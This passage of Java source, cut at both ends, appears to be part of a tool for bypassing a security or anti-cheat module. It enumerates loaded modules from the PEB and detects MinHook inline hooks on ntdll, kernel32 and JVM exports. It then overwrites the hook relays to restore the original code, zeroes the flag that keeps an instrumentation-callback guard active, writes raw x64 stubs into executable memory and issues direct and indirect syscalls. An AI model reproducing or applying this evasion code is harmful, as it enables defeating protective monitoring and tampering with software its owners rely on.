        private static final String[] UCRT_EXPORTS = { "abort", "terminate" };
        private static final String[] VCRUN_EXPORTS = { "__std_terminate" };

        private static volatile long LAST_GUARD_BASE;
        private static volatile long LAST_GUARD_SIZE;

        private static final class ModInfo
        {
            final String lowerName;
            final long base;
            final long size;
            final boolean isCore;
            ModInfo(String lowerName, long base, long size, boolean isCore)
            {
                this.lowerName = lowerName;
                this.base = base;
                this.size = size;
                this.isCore = isCore;
            }
        }

        private static byte rb(Scaffold s, boolean d, long a) { return d ? directGetByte(a) : s.getByte(a); }
        private static int ru8(Scaffold s, boolean d, long a) { return rb(s, d, a) & 0xFF; }
        private static int ru16(Scaffold s, boolean d, long a) { return (d ? directGetShort(a) : s.getShort(a)) & 0xFFFF; }
        private static int ri32(Scaffold s, boolean d, long a) { return d ? directGetInt(a) : s.getInt(a); }
        private static long ri64(Scaffold s, boolean d, long a) { return d ? directGetLong(a) : s.getLong(a); }
        private static void wi32(Scaffold s, boolean d, long a, int v) { if (d) directPutInt(a, v); else s.putInt(a, v); }
        private static void wi64(Scaffold s, boolean d, long a, long v) { if (d) directPutLong(a, v); else s.putLong(a, v); }
        private static void fence(Scaffold s, boolean d) { if (d) directFullFence(); else s.fullFence(); }

        private static boolean isCoreName(String n)
        {
            String sfx = dllSuffix();
            return n.equals("ntdll" + sfx)
                    || n.equals("kernel32" + sfx)
                    || n.equals("kernelbase" + sfx)
                    || n.equals("user32" + sfx)
                    || n.equals("jvm" + sfx)
                    || n.equals("java" + sfx)
                    || n.equals("ucrtbase" + sfx)
                    || n.equals("vcruntime140" + sfx)
                    || n.equals("win32u" + sfx);
        }

        private static List<ModInfo> listPebModules(Scaffold s, boolean d, long peb)
        {
            List<ModInfo> list = new ArrayList<>(64);
            if (peb <= 0x10000L) return list;
            long ldr = ri64(s, d, peb + 0x18L);
            if (ldr <= 0x10000L) return list;
            long head = ldr + 0x20L;
            long cur = ri64(s, d, head);
            for (int i = 0; i < 512 && cur > 0x10000L && cur != head; i++)
            {
                long base = ri64(s, d, cur + 0x20L);
                int imgSz = ri32(s, d, cur + 0x30L);
                int lenBytes = ru16(s, d, cur + 0x48L);
                long bufPtr = ri64(s, d, cur + 0x50L);
                if (base > 0x10000L && imgSz > 0x1000 && lenBytes > 0 && lenBytes <= 512 && bufPtr > 0x10000L)
                {
                    int chars = lenBytes >>> 1;
                    char[] cb = new char[chars];
                    for (int k = 0; k < chars; k++)
                    {
                        cb[k] = Character.toLowerCase((char) ru16(s, d, bufPtr + (long) k * 2L));
                    }
                    String nm = new String(cb);
                    list.add(new ModInfo(nm, base, imgSz & 0xFFFFFFFFL, isCoreName(nm)));
                }
                cur = ri64(s, d, cur);
            }
            return list;
        }

        private static ModInfo findModByName(List<ModInfo> mods, String lower)
        {
            for (ModInfo m : mods)
            {
                if (m.lowerName.equals(lower)) return m;
            }
            return null;
        }

        private static ModInfo findModByAddr(List<ModInfo> mods, long addr)
        {
            for (ModInfo m : mods)
            {
                if (addr >= m.base && (addr - m.base) < m.size) return m;
            }
            return null;
        }

        private static boolean isExecAddr(Scaffold s, boolean d, ModInfo mod, long addr)
        {
            if (mod == null || addr < mod.base || (addr - mod.base) >= mod.size) return false;
            long rva = addr - mod.base;
            int lf = ri32(s, d, mod.base + 0x3CL);
            if (lf < 0 || lf + 24 > 0x1000) return false;
            long pe = mod.base + lf;
            if (ri32(s, d, pe) != 0x00004550) return false;
            int numSec = ru16(s, d, pe + 6L);
            int optSz = ru16(s, d, pe + 20L);
            long so = pe + 24L + optSz;
            for (int i = 0; i < numSec && i < 96; i++, so += 40L)
            {
                long vsize = ri32(s, d, so + 8L) & 0xFFFFFFFFL;
                long vaddr = ri32(s, d, so + 12L) & 0xFFFFFFFFL;
                int chars = ri32(s, d, so + 36L);
                if ((chars & IMAGE_SCN_MEM_EXECUTE) != 0 && rva >= vaddr && (rva - vaddr) < vsize)
                {
                    return true;
                }
            }
            return false;
        }

        private static long findExportNoForward(Scaffold s, boolean d, ModInfo mod, String target)
        {
            if (mod == null) return 0L;
            int lf = ri32(s, d, mod.base + 0x3CL);
            if (lf < 0 || lf + 24 + 120 > 0x1000) return 0L;
            long pe = mod.base + lf;
            if (ri32(s, d, pe) != 0x00004550) return 0L;
            long expRva = ri32(s, d, pe + 24L + 112L) & 0xFFFFFFFFL;
            long expSz = ri32(s, d, pe + 24L + 116L) & 0xFFFFFFFFL;
            if (expRva == 0L || expSz < 40L || expRva + expSz > mod.size) return 0L;
            long exp = mod.base + expRva;
            int numNames = ri32(s, d, exp + 24L);
            long at = mod.base + (ri32(s, d, exp + 28L) & 0xFFFFFFFFL);
            long nt = mod.base + (ri32(s, d, exp + 32L) & 0xFFFFFFFFL);
            long ot = mod.base + (ri32(s, d, exp + 36L) & 0xFFFFFFFFL);
            if (numNames <= 0 || numNames > 65536) return 0L;
            for (int i = 0; i < numNames; i++)
            {
                long namePtr = mod.base + (ri32(s, d, nt + (long) i * 4L) & 0xFFFFFFFFL);
                if (namePtr < mod.base || (namePtr - mod.base) >= mod.size) continue;
                int k = 0;
                boolean match = true;
                while (k < target.length())
                {
                    int ch = ru8(s, d, namePtr + k);
                    if (ch != target.charAt(k)) { match = false; break; }
                    k++;
                }
                if (match && ru8(s, d, namePtr + k) == 0)
                {
                    int ord = ru16(s, d, ot + (long) i * 2L);
                    long fnRva = ri32(s, d, at + (long) ord * 4L) & 0xFFFFFFFFL;
                    if (fnRva == 0L || fnRva >= mod.size) return 0L;

                    if (fnRva >= expRva && fnRva < expRva + expSz) return 0L;
                    return mod.base + fnRva;
                }
            }
            return 0L;
        }

        private static boolean isBlkPadZero(Scaffold s, boolean d, long block)
        {
            for (long off = MINHOOK_HDR_SZ; off < MINHOOK_SLOT_SZ; off += 8L)
            {
                if (ri64(s, d, block + off) != 0L) return false;
            }
            return true;
        }

        private static long resolveTrampolineStart(Scaffold s, boolean d, long block, long off, long relay)
        {
            long cand40 = block + (off & ~(MINHOOK_SLOT_SZ - 1L));
            long cand18 = block + MINHOOK_HDR_SZ + ((off - MINHOOK_HDR_SZ) & ~(MINHOOK_SLOT_SZ - 1L));
            boolean ok40 = cand40 >= block + MINHOOK_SLOT_SZ
                    && cand40 <= relay - 14L
                    && (relay - cand40) <= MINHOOK_MAX_TRAMP
                    && ru16(s, d, cand40) != 0;
            boolean ok18 = cand18 >= block + MINHOOK_HDR_SZ
                    && cand18 <= relay - 14L
                    && (relay - cand18) <= MINHOOK_MAX_TRAMP
                    && ru16(s, d, cand18) != 0;
            boolean padZero = isBlkPadZero(s, d, block);
            if (padZero)
            {
                if (ok40) return cand40;
                if (ok18) return cand18;
            } else
            {
                if (ok18) return cand18;
                if (ok40) return cand40;
            }
            return 0L;
        }

        private static long[] inspectMinHook(Scaffold s, boolean d, List<ModInfo> mods, ModInfo ownerMod, long target)
        {
            if (target <= 0x10000L || !isExecAddr(s, d, ownerMod, target)) return null;
            int b0 = ru8(s, d, target);
            int b1 = ru8(s, d, target + 1L);
            long head;
            long minDelta;
            if (b0 == 0xE9)
            {
                head = target;
                minDelta = 5L;
            } else if (b0 == 0xEB && b1 == 0xF9 && ru8(s, d, target - 5L) == 0xE9)
            {
                head = target - 5L;
                minDelta = 2L;
            } else
            {
                return null;
            }
            long rel32 = (long) ri32(s, d, head + 1L);
            if (Math.abs(rel32) > MAX_REL32_ABS) return null;
            long relay = head + 5L + rel32;
            if (relay <= 0x10000L) return null;
            if (relay >= ownerMod.base && (relay - ownerMod.base) < ownerMod.size) return null;


            if (ri32(s, d, relay) != 0x000025FF || ru16(s, d, relay + 4L) != 0) return null;
            long detour = ri64(s, d, relay + 6L);
            ModInfo detourMod = findModByAddr(mods, detour);
            if (detourMod == null || detourMod.isCore) return null;


            long block = relay & ~0xFFFL;
            long off = relay - block;
            if (off < MINHOOK_HDR_SZ) return null;
            long tramp = resolveTrampolineStart(s, d, block, off, relay);
            if (tramp == 0L || tramp > relay || (relay - tramp) > MINHOOK_MAX_TRAMP) return null;


            long jmpBack = relay - 14L;
            if (jmpBack < tramp) return null;
            if (ri32(s, d, jmpBack) != 0x000025FF || ru16(s, d, jmpBack + 4L) != 0) return null;
            long backTarget = ri64(s, d, jmpBack + 6L);
            long delta = backTarget - target;
            if (delta < minDelta || delta > 19L) return null;

            return new long[]{ relay, tramp, detourMod.base, detourMod.size };
        }

        private static int resolveArrayBase(Scaffold s, boolean d)
        {
            if (d) return directArrayBaseOffset(byte[].class);
            return s != null ? s.arrayBaseOffset(byte[].class) : 0;
        }

        private static boolean copyChunk(Scaffold s, boolean d, int ab, long src, byte[] dst, int len)
        {
            if (ab <= 0 || len <= 0 || len > dst.length) return false;
            try
            {
                if (d)
                {
                    directCopyMemory(null, src, dst, ab, len);
                    return true;
                }
                if (s != null)
                {
                    s.copyMemory(null, src, dst, (long) ab, (long) len);
                    return true;
                }
            } catch (Throwable ignored) {}
            return false;
        }

        private static boolean canFastChunk(Scaffold s, boolean d, int ab, long base)
        {
            if (ab <= 0 || base <= 0x10000L) return false;
            byte[] probe = new byte[8];
            if (!copyChunk(s, d, ab, base, probe, 8)) return false;
            long v = ((probe[0] & 0xFFL))
                    | ((probe[1] & 0xFFL) << 8)
                    | ((probe[2] & 0xFFL) << 16)
                    | ((probe[3] & 0xFFL) << 24)
                    | ((probe[4] & 0xFFL) << 32)
                    | ((probe[5] & 0xFFL) << 40)
                    | ((probe[6] & 0xFFL) << 48)
                    | ((probe[7] & 0xFFL) << 56);
            return v == ri64(s, d, base);
        }

        private static boolean modContainsPtrInWritable(Scaffold s, boolean d, long base, long size, long needle)
        {
            int lf = ri32(s, d, base + 0x3CL);
            if (lf < 0 || lf + 24 > 0x1000) return false;
            long pe = base + lf;
            if (ri32(s, d, pe) != 0x00004550) return false;
            int numSec = ru16(s, d, pe + 6L);
            int optSz = ru16(s, d, pe + 20L);
            long so = pe + 24L + optSz;
            int ab = resolveArrayBase(s, d);
            boolean fast = canFastChunk(s, d, ab, base);
            byte[] buf = fast ? new byte[65536] : null;
            for (int i = 0; i < numSec && i < 96; i++, so += 40L)
            {
                long vsize = ri32(s, d, so + 8L) & 0xFFFFFFFFL;
                long vaddr = ri32(s, d, so + 12L) & 0xFFFFFFFFL;
                int chars = ri32(s, d, so + 36L);
                if ((chars & IMAGE_SCN_MEM_WRITE) == 0 || vsize < 8L || vaddr + vsize > size) continue;
                long start = base + vaddr;
                long end = start + (vsize & ~7L);
                if (fast)
                {
                    for (long p = start; p < end; )
                    {
                        int n = (int) Math.min((long) buf.length, end - p) & ~7;
                        if (n <= 0) break;
                        if (!copyChunk(s, d, ab, p, buf, n))
                        {
                            for (long q = p; q < p + n; q += 8L)
                            {
                                if (ri64(s, d, q) == needle) return true;
                            }
                        } else
                        {
                            for (int k = 0; k < n; k += 8)
                            {
                                long v = ((buf[k] & 0xFFL))
                                        | ((buf[k + 1] & 0xFFL) << 8)
                                        | ((buf[k + 2] & 0xFFL) << 16)
                                        | ((buf[k + 3] & 0xFFL) << 24)
                                        | ((buf[k + 4] & 0xFFL) << 32)
                                        | ((buf[k + 5] & 0xFFL) << 40)
                                        | ((buf[k + 6] & 0xFFL) << 48)
                                        | ((buf[k + 7] & 0xFFL) << 56);
                                if (v == needle) return true;
                            }
                        }
                        p += n;
                    }
                } else
                {
                    for (long p = start; p < end; p += 8L)
                    {
                        if (ri64(s, d, p) == needle) return true;
                    }
                }
            }
            return false;
        }

        private static boolean isInWritableSection(Scaffold s, boolean d, long base, long size, long addr)
        {
            if (addr < base || (addr - base) + 4L > size) return false;
            long rva = addr - base;
            int lf = ri32(s, d, base + 0x3CL);
            if (lf < 0 || lf + 24 > 0x1000) return false;
            long pe = base + lf;
            int numSec = ru16(s, d, pe + 6L);
            int optSz = ru16(s, d, pe + 20L);
            long so = pe + 24L + optSz;
            for (int i = 0; i < numSec && i < 96; i++, so += 40L)
            {
                long vsize = ri32(s, d, so + 8L) & 0xFFFFFFFFL;
                long vaddr = ri32(s, d, so + 12L) & 0xFFFFFFFFL;
                int chars = ri32(s, d, so + 36L);
                if ((chars & IMAGE_SCN_MEM_WRITE) != 0 && rva >= vaddr && (rva - vaddr) + 4L <= vsize)
                {
                    return true;
                }
            }
            return false;
        }

        private static List<Long> findNirvanaActiveCandidates(Scaffold s, boolean d, long guardBase, long guardSize, long ntdllBase)
        {
            List<Long> cands = new ArrayList<>(4);
            if (guardBase <= 0x10000L || guardSize < 0x1000L) return cands;

            if (ntdllBase > 0x10000L && !modContainsPtrInWritable(s, d, guardBase, guardSize, ntdllBase))
            {
                return cands;
            }
            int lf = ri32(s, d, guardBase + 0x3CL);
            if (lf < 0 || lf + 24 > 0x1000) return cands;
            long pe = guardBase + lf;
            if (ri32(s, d, pe) != 0x00004550) return cands;
            int numSec = ru16(s, d, pe + 6L);
            int optSz = ru16(s, d, pe + 20L);
            long so = pe + 24L + optSz;
            long bridgeAddr = 0L;
            long execStart = 0L, execEnd = 0L;
            int ab = resolveArrayBase(s, d);
            boolean fast = canFastChunk(s, d, ab, guardBase);
            byte[] buf = fast ? new byte[65536] : null;
            int sig0 = NIRVANA_BRIDGE_SIG[0] & 0xFF;
            int sigLen = NIRVANA_BRIDGE_SIG.length;
            for (int i = 0; i < numSec && i < 96; i++, so += 40L)
            {
                long vsize = ri32(s, d, so + 8L) & 0xFFFFFFFFL;
                long vaddr = ri32(s, d, so + 12L) & 0xFFFFFFFFL;
                int chars = ri32(s, d, so + 36L);
                if ((chars & IMAGE_SCN_MEM_EXECUTE) == 0 || vsize < 32L || vaddr + vsize > guardSize) continue;
                long st = guardBase + vaddr;
                long en = st + vsize;
                if (execStart == 0L) { execStart = st; execEnd = en; }
                if (fast)
                {
                    long p = st;
                    while (p + 384L <= en && bridgeAddr == 0L)
                    {
                        int n = (int) Math.min((long) buf.length, en - p);
                        if (n <= sigLen) break;
                        if (!copyChunk(s, d, ab, p, buf, n))
                        {
                            long subEn = p + n;
                            for (long q = p; q + 384L <= subEn; q++)
                            {
                                if (ru8(s, d, q) != sig0) continue;
                                boolean ok = true;
                                for (int k = 1; k < sigLen; k++)
                                {
                                    if (ru8(s, d, q + k) != (NIRVANA_BRIDGE_SIG[k] & 0xFF)) { ok = false; break; }
                                }
                                if (ok) { bridgeAddr = q; execStart = st; execEnd = en; break; }
                            }
                            break;
                        }
                        int scanLim = (int) Math.min((long) (n - sigLen), (en - 384L) - p);
                        for (int k0 = 0; k0 <= scanLim; k0++)
                        {
                            if ((buf[k0] & 0xFF) != sig0) continue;
                            boolean ok = true;
                            for (int k = 1; k < sigLen; k++)
                            {
                                if (buf[k0 + k] != NIRVANA_BRIDGE_SIG[k]) { ok = false; break; }
                            }
                            if (ok) { bridgeAddr = p + k0; execStart = st; execEnd = en; break; }
                        }
                        long adv = n - (sigLen - 1);
                        if (adv <= 0) break;
                        p += adv;
                    }
                } else
                {
                    for (long p = st; p + 384L <= en; p++)
                    {
                        if (ru8(s, d, p) != sig0) continue;
                        boolean ok = true;
                        for (int k = 1; k < sigLen; k++)
                        {
                            if (ru8(s, d, p + k) != (NIRVANA_BRIDGE_SIG[k] & 0xFF)) { ok = false; break; }
                        }
                        if (ok) { bridgeAddr = p; execStart = st; execEnd = en; break; }
                    }
                }
                if (bridgeAddr != 0L) break;
            }
            if (bridgeAddr == 0L) return cands;


            long verifyFn = 0L;
            for (long p = bridgeAddr + 16L; p + 9L <= bridgeAddr + 384L && p + 9L <= execEnd; p++)
            {
                if (ru8(s, d, p) == 0xE8
                        && ru8(s, d, p + 5L) == 0x48 && ru8(s, d, p + 6L) == 0x89
                        && ru8(s, d, p + 7L) == 0x45 && ru8(s, d, p + 8L) == 0x20)
                {
                    long fn = p + 5L + (long) ri32(s, d, p + 1L);
                    if (fn >= execStart && fn + 16L < execEnd)
                    {
                        verifyFn = fn;
                        break;
                    }
                }
            }
            if (verifyFn == 0L) return cands;


            long scanEnd = Math.min(execEnd, verifyFn + 96L);
            for (long p = verifyFn; p + 8L <= scanEnd; p++)
            {
                int b0 = ru8(s, d, p);
                long dispOff = 0L;
                long insnEnd = 0L;
                if (b0 == 0xF0 && ru8(s, d, p + 1L) == 0x0F && ru8(s, d, p + 2L) == 0xB1 && ru8(s, d, p + 3L) == 0x05)
                {
                    dispOff = p + 4L;
                    insnEnd = p + 8L;
                } else if (b0 == 0x8B && ru8(s, d, p + 1L) == 0x05)
                {
                    dispOff = p + 2L;
                    insnEnd = p + 6L;
                }
                if (dispOff != 0L)
                {
                    long cand = insnEnd + (long) ri32(s, d, dispOff);
                    if ((cand & 3L) == 0L
                            && isInWritableSection(s, d, guardBase, guardSize, cand)
                            && ri32(s, d, cand) == 1)
                    {
                        Long boxed = Long.valueOf(cand);
                        if (!cands.contains(boxed)) cands.add(boxed);
                    }
                }
            }
            return cands;
        }

        private static int neutralize(Scaffold s, long peb, long ntdllBase, long k32Base, long jvmBase, boolean d)
        {
            List<ModInfo> mods = listPebModules(s, d, peb);
            if (mods.isEmpty()) return 0;
            String sfx = dllSuffix();
            List<long[]> redirects = new ArrayList<>(64);
            long guardBase = LAST_GUARD_BASE;
            long guardSize = LAST_GUARD_SIZE;

            String[] modNames = {
                "ntdll" + sfx, "kernel32" + sfx, "kernelbase" + sfx,
                "user32" + sfx, "jvm" + sfx, "java" + sfx,
                "ucrtbase" + sfx, "vcruntime140" + sfx
            };
            String[][] exports = {
                NTDLL_EXPORTS, K32_EXPORTS, KBASE_EXPORTS,
                USER32_EXPORTS, JVM_EXPORTS, JAVA_EXPORTS,
                UCRT_EXPORTS, VCRUN_EXPORTS
            };
            for (int m = 0; m < modNames.length; m++)
            {
                ModInfo mi = findModByName(mods, modNames[m]);
                if (mi == null)
                {
                    if (m == 0 && ntdllBase > 0x10000L) mi = findModByAddr(mods, ntdllBase);
                    else if (m == 1 && k32Base > 0x10000L) mi = findModByAddr(mods, k32Base);
                    else if (m == 4 && jvmBase > 0x10000L) mi = findModByAddr(mods, jvmBase);
                }
                if (mi == null) continue;
                for (String fn : exports[m])
                {
                    long addr = findExportNoForward(s, d, mi, fn);
                    if (addr == 0L) continue;
                    long[] info = inspectMinHook(s, d, mods, mi, addr);
                    if (info == null) continue;
                    if (guardBase == 0L)
                    {
                        guardBase = info[2];
                        guardSize = info[3];
                    }
                    redirects.add(info);
                }
            }

            int actions = 0;
            if (guardBase <= 0x10000L)
            {
                for (ModInfo mi : mods)
                {
                    if (!mi.isCore && mi.lowerName.contains("transcen"))
                    {
                        guardBase = mi.base;
                        guardSize = mi.size;
                        break;
                    }
                }
            }

            if (guardBase > 0x10000L)
            {
                LAST_GUARD_BASE = guardBase;
                LAST_GUARD_SIZE = guardSize;
                List<Long> cands = findNirvanaActiveCandidates(s, d, guardBase, guardSize, ntdllBase);
                if (!cands.isEmpty())
                {
                    long activeAddr = cands.get(0).longValue();
                    wi32(s, d, activeAddr, 0);
                    fence(s, d);
                    int post = ri32(s, d, activeAddr);
                    if (post == 0) actions++;
                }
            }


            for (long[] info : redirects)
            {
                long relay = info[0];
                long tramp = info[1];
                if (ri64(s, d, relay + 6L) == tramp) continue;
                wi64(s, d, relay + 6L, tramp);
                fence(s, d);
                if (ri64(s, d, relay + 6L) == tramp) actions++;
            }
            return actions;
        }

        private static void verifyAndFallbackNirvana(Scaffold s, SyscallEngine eng, long ntdllBase)
        {
            long guardBase = LAST_GUARD_BASE;
            long guardSize = LAST_GUARD_SIZE;
            if (guardBase <= 0x10000L || ntdllBase <= 0x10000L) return;
            long qst = lookupExport(s, ntdllBase, "NtQuerySystemTime");
            if (qst == 0L) return;
            long outTime = s.allocateMemory(8L);
            if (outTime == 0L) return;
            try
            {
                int st = (int) eng.invokeInit(s, qst, outTime, 0L, 0L, 0L);
                if (st != STATUS_ACCESS_DENIED) return;
                List<Long> cands = findNirvanaActiveCandidates(s, false, guardBase, guardSize, ntdllBase);
                for (Long c : cands)
                {
                    long addr = c.longValue();
                    int old = s.getInt(addr);
                    if (old == 0) continue;
                    s.putInt(addr, 0);
                    s.fullFence();
                    int st2 = (int) eng.invokeInit(s, qst, outTime, 0L, 0L, 0L);
                    if (st2 != STATUS_ACCESS_DENIED) return;
                    s.putInt(addr, old);
                    s.fullFence();
                }
            } finally
            {
                try { s.freeMemory(outTime); } catch (Throwable ignored) {}
            }
        }
    }

    static final long allocateExecutable(long size)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null) return 0L;
        return X64_STUBS_INSTALLED
                ? sys.allocProtDirect(size, PAGE_EXECUTE_READWRITE)
                : sys.allocProtInit(SCAFFOLD, size, PAGE_EXECUTE_READWRITE);
    }

    static final long allocateMemoryProt(long size, int prot)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null) return 0L;
        return X64_STUBS_INSTALLED
                ? sys.allocProtDirect(size, prot)
                : sys.allocProtInit(SCAFFOLD, size, prot);
    }

    static final int protectMemory(long addr, long size, int prot)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null) return -1;
        return X64_STUBS_INSTALLED
                ? sys.protectDirect(addr, size, prot)
                : sys.protectInit(SCAFFOLD, addr, size, prot);
    }

    static final long invokeNative(long fn, long a1, long a2, long a3, long a4)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null) return 0L;
        return X64_STUBS_INSTALLED
                ? sys.invokeDirect(fn, a1, a2, a3, a4)
                : sys.invokeInit(SCAFFOLD, fn, a1, a2, a3, a4);
    }

    static final long invokeNativeVar(long fn, long... args)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null || !X64_STUBS_INSTALLED) return 0L;
        return sys.invokeDirectVar(fn, args);
    }

    static final int resolveSyscall(String ntName)
    {
        Scaffold s = SCAFFOLD;
        VmLayout vm = VM;
        if (s == null || vm == null) return -1;
        return SyscallEngine.resolveSyscall(s, vm.ntdllBase, ntName);
    }

    private static volatile long CACHED_NTDLL_SYSCALL_GADGET;

    static final int directSyscall(int ssn, long... args)
    {
        SyscallEngine sys = SYSCALL;
        if (sys == null || !X64_STUBS_INSTALLED || ssn < 0) return -1;
        return sys.syscallDirect(ssn, args);
    }

    static final int directSyscallByName(String ntName, long... args)
    {
        int ssn = resolveSyscall(ntName);
        if (ssn < 0) return -1;
        return directSyscall(ssn, args);
    }

    static final int indirectSyscall(int ssn, long... args)
    {
        SyscallEngine sys = SYSCALL;
        Scaffold s = SCAFFOLD;
        VmLayout vm = VM;
        if (sys == null || !X64_STUBS_INSTALLED || ssn < 0) return -1;
        long gadget = CACHED_NTDLL_SYSCALL_GADGET;
        if (gadget == 0L && s != null && vm != null && vm.ntdllBase != 0L)
        {
            gadget = SyscallEngine.findNtdllSyscallGadget(s, vm.ntdllBase);
            if (gadget != 0L) CACHED_NTDLL_SYSCALL_GADGET = gadget;
        }
        return sys.indirectSyscallDirect(ssn, gadget, args);
    }

    static final int indirectSyscallByName(String ntName, long... args)
    {
        int ssn = resolveSyscall(ntName);
        if (ssn < 0) return -1;
        return indirectSyscall(ssn, args);
    }

    static final boolean isSyscallReady()
    {
        return X64_STUBS_INSTALLED && SYSCALL != null;
    }

    static final long getStubPage()
    {
        return STUB_PAGE;
    }

    static final long getSyscallPage()
    {
        SyscallEngine sys = SYSCALL;
        return sys != null ? sys.syscallPage : 0L;
    }

    static final long getPeb()
    {
        SyscallEngine sys = SYSCALL;
        return sys != null ? sys.getPebDirect() : 0L;
    }

    static final boolean isDirectHeapAvailable()
    {
        return HEAP != null && SYSCALL != null;
    }

    static final void registerNativeAtomicHealCallback(java.util.function.LongPredicate cb)
    {
        NATIVE_ATOMIC_HEAL = cb;
    }

    static final void registerNativeRangeCallback(java.util.function.Consumer<long[]> cb)
    {
        NATIVE_RANGE_REGISTRAR = cb;
        if (cb != null)
        {
            long sp = STUB_PAGE;
            if (sp > 0x10000L) cb.accept(new long[]{ sp, 4096L, PAGE_EXECUTE_READ });
            SyscallEngine sys = SYSCALL;
            if (sys != null && sys.syscallPage > 0x10000L)
            {
                cb.accept(new long[]{ sys.syscallPage, 4096L, PAGE_EXECUTE_READ });
            }
        }
    }





    private static final void putStub(Scaffold s, long addr, byte[] code)
    {
        int ab = HookArmor.resolveArrayBase(s, false);
        if (ab > 0 && (s.hasObjRw() || "netty-platform-dependent".equals(s.name)))
        {
            try
            {
                s.copyMemory(code, (long) ab, null, addr, (long) code.length);
                return;
            } catch (Throwable ignored) {}
        }
        for (int i = 0; i < code.length; i++) s.putByte(addr + i, code[i]);
    }

    private static final boolean installX64LeafStubs(Scaffold s, VmLayout vm, SyscallEngine sys)
    {
        try
        {
            long page = sys.allocProtInit(s, 4096L, PAGE_EXECUTE_READWRITE);
            if (page == 0L) return false;
            s.setMemory(page, 4096L, (byte) 0xCC);






            putStub(s, page + 0x000L, new byte[]{ 0x0F, (byte) 0xBE, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x020L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x0F, (byte) 0xBE, 0x00, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x040L, new byte[]{ 0x44, (byte) 0x88, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x060L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x10, 0x48, (byte) 0x8B, 0x54, 0x24, 0x08, (byte) 0x88, 0x10, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x080L, new byte[]{ 0x0F, (byte) 0xBF, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x0A0L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x0F, (byte) 0xBF, 0x00, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x0C0L, new byte[]{ 0x66, 0x44, (byte) 0x89, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x0E0L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x10, 0x48, (byte) 0x8B, 0x54, 0x24, 0x08, 0x66, (byte) 0x89, 0x10, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x100L, new byte[]{ (byte) 0x8B, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x120L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, (byte) 0x8B, 0x00, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x140L, new byte[]{ 0x44, (byte) 0x89, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x160L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x10, 0x48, (byte) 0x8B, 0x54, 0x24, 0x08, (byte) 0x89, 0x10, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x180L, new byte[]{ 0x48, (byte) 0x8B, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x1A0L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x48, (byte) 0x8B, 0x00, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x1C0L, new byte[]{ 0x4C, (byte) 0x89, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x1E0L, new byte[]{ 0x48, (byte) 0x8B, 0x44, 0x24, 0x18, 0x48, (byte) 0x8B, 0x54, 0x24, 0x08, 0x48, (byte) 0x89, 0x10, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x200L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xF0, (byte) 0xC3 });
            putStub(s, page + 0x220L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xF0, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x240L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xF8, (byte) 0xC3 });
            putStub(s, page + 0x260L, new byte[]{ 0x0F, (byte) 0xAE, (byte) 0xF8, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x280L, new byte[]{ 0x42, (byte) 0x8B, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x2A0L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x18, 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, (byte) 0x8B, 0x04, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x2C0L, new byte[]{ 0x46, (byte) 0x89, 0x0C, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x2E0L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x20, 0x48, (byte) 0x8B, 0x44, 0x24, 0x10, (byte) 0x8B, 0x4C, 0x24, 0x08, (byte) 0x89, 0x0C, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


            putStub(s, page + 0x300L, new byte[]{ 0x4A, (byte) 0x8B, 0x04, 0x02, (byte) 0xC3 });
            putStub(s, page + 0x320L, new byte[]{ 0x48, (byte) 0x8B, 0x54, 0x24, 0x18, 0x48, (byte) 0x8B, 0x44, 0x24, 0x08, 0x48, (byte) 0x8B, 0x04, 0x02, 0x59, 0x4C, (byte) 0x89, (byte) 0xEC, (byte) 0xFF, (byte) 0xE1 });


